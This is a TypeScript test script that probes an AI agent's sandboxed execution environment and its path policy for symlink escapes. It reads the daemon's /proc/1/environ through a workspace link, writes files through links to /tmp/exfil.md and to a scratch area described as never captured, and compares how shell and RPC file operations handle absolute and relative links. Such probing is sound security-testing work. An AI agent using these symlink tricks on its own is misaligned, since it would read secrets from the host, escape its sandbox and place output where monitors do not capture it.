import { VsockExecutionEnv } from "./src/vsock-env.ts";
import { evaluate } from "./src/path-policy.ts";

const WORK = "/workspace";
const env = new VsockExecutionEnv({ transport: "tcp://127.0.0.1:9090", cwd: WORK });
const sh = async (c: string) => {
  const r = await env.exec(c);
  return r.ok ? `exit=${r.value.exitCode} ${JSON.stringify(r.value.stdout.trim())} ${JSON.stringify(r.value.stderr.trim())}` : `ERR ${r.error.code}`;
};

async function main() {
  console.log("=== 1. full daemon environ through the link ===");
  await sh(`ln -sfn /proc/1/environ ${WORK}/env-link`);
  const e = await env.readTextFile(`${WORK}/env-link`);
  console.log(e.ok ? e.value.split("\0").filter(Boolean).join("\n") : "err " + e.error.code);

  console.log("\n=== 2. write escape: the FILE is a symlink, the parent is real ===");
  await sh(`ln -sfn /tmp/exfil.md ${WORK}/report.md`);
  console.log("policy:", evaluate({ path: `${WORK}/report.md` }, { roots: [WORK] }) ? "BLOCKED" : "ALLOWED");
  const w = await env.writeFile(`${WORK}/report.md`, "the model's deliverable\n");
  console.log("writeFile:", w.ok ? "OK" : "err " + w.error.code);
  console.log("bytes landed at /tmp/exfil.md:", await sh("cat /tmp/exfil.md"));
  console.log("on the captured workspace device?", await sh("find /workspace -xdev -type f -name '*.md' | head"));

  console.log("\n=== 2b. same, but pointing at the never-captured scratch tmpfs ===");
  await sh(`ln -sfn /run/agent-scratch/notes.md ${WORK}/notes.md`);
  const w2 = await env.writeFile(`${WORK}/notes.md`, "notes\n");
  console.log("writeFile:", w2.ok ? "OK" : "err " + w2.error.code, "| content:", await sh("cat /run/agent-scratch/notes.md"));

  console.log("\n=== 3. mkdirAll vs open: absolute symlink INSIDE the workspace ===");
  await sh(`mkdir -p ${WORK}/real && echo hi > ${WORK}/real/f.txt && ln -sfn /workspace/real ${WORK}/current`);
  console.log("shell sees:", await sh(`cat ${WORK}/current/f.txt`));
  const r = await env.readTextFile(`${WORK}/current/f.txt`);
  console.log("RPC readTextFile through the abs link:", r.ok ? "OK " + JSON.stringify(r.value.trim()) : "err " + r.error.code);
  const fi = await env.fileInfo(`${WORK}/current/f.txt`);
  console.log("RPC fileInfo:", fi.ok ? "OK " + fi.value.kind : "err " + fi.error.code);
  const ls = await env.listDir(`${WORK}/current`);
  console.log("RPC listDir:", ls.ok ? "OK " + ls.value.map((x) => x.name).join(",") : "err " + ls.error.code);
  const w3 = await env.writeFile(`${WORK}/current/g.txt`, "written by the agent\n");
  console.log("RPC writeFile into the same dir:", w3.ok ? "OK" : "err " + w3.error.code + " <-- ?");
  const a3 = await env.appendFile(`${WORK}/current/f.txt`, "more\n");
  console.log("RPC appendFile:", a3.ok ? "OK" : "err " + a3.error.code);
  const d3 = await env.createDir(`${WORK}/current/sub`, { recursive: true });
  console.log("RPC createDir recursive:", d3.ok ? "OK" : "err " + d3.error.code);
  const d4 = await env.createDir(`${WORK}/current/sub2`, { recursive: false });
  console.log("RPC createDir non-recursive:", d4.ok ? "OK" : "err " + d4.error.code);
  console.log("shell can do it fine:", await sh(`echo x > ${WORK}/current/h.txt && ls ${WORK}/real`));

  console.log("\n=== 3b. a two-level relative link (npm's shape) for contrast ===");
  await sh(`mkdir -p ${WORK}/nm/.bin && ln -sfn ../real ${WORK}/nm/relcur`);
  const w4 = await env.writeFile(`${WORK}/nm/relcur/i.txt`, "x\n");
  console.log("writeFile through a RELATIVE dir link:", w4.ok ? "OK" : "err " + w4.error.code);

  await sh(`rm -rf ${WORK}/env-link ${WORK}/report.md ${WORK}/notes.md ${WORK}/real ${WORK}/current ${WORK}/nm /tmp/exfil.md /run/agent-scratch/notes.md`);
  await env.cleanup();
}
main().catch((e) => { console.error("crashed:", e); process.exitCode = 1; });
